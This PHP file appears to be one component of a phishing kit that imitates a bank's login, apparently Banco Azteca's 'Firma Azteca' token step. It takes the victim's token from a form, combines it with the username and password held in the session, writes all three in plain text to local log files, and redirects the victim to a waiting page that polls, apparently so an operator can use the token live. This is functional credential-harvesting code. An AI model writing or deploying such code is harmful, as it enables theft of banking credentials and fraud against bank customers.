<?php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Si viene el token del formulario de acces.php
    if (isset($_POST['token_completo'])) {
        $token = $_POST['token_completo'];
        
        $usuario = isset($_SESSION['usuario']) ? $_SESSION['usuario'] : 'No disponible';
        $clave = isset($_SESSION['clave']) ? $_SESSION['clave'] : 'No disponible';

        // Guardar estado inicial del token recibido
        $_SESSION['token'] = $token;
        $_SESSION['estado_token'] = 'pendiente'; // pendiente, valido o invalido

        $registro = "Fecha: " . date("Y-m-d H:i:s") . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Firma Azteca / Token: " . $token . " | Estado: Token Recibido\n";

        @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);
        @file_put_contents("datos.txt", $registro, FILE_APPEND);

        // Redirigir a una página de espera activa (polling)
        header("Location: espera.php");
        exit();
    }
}
?>
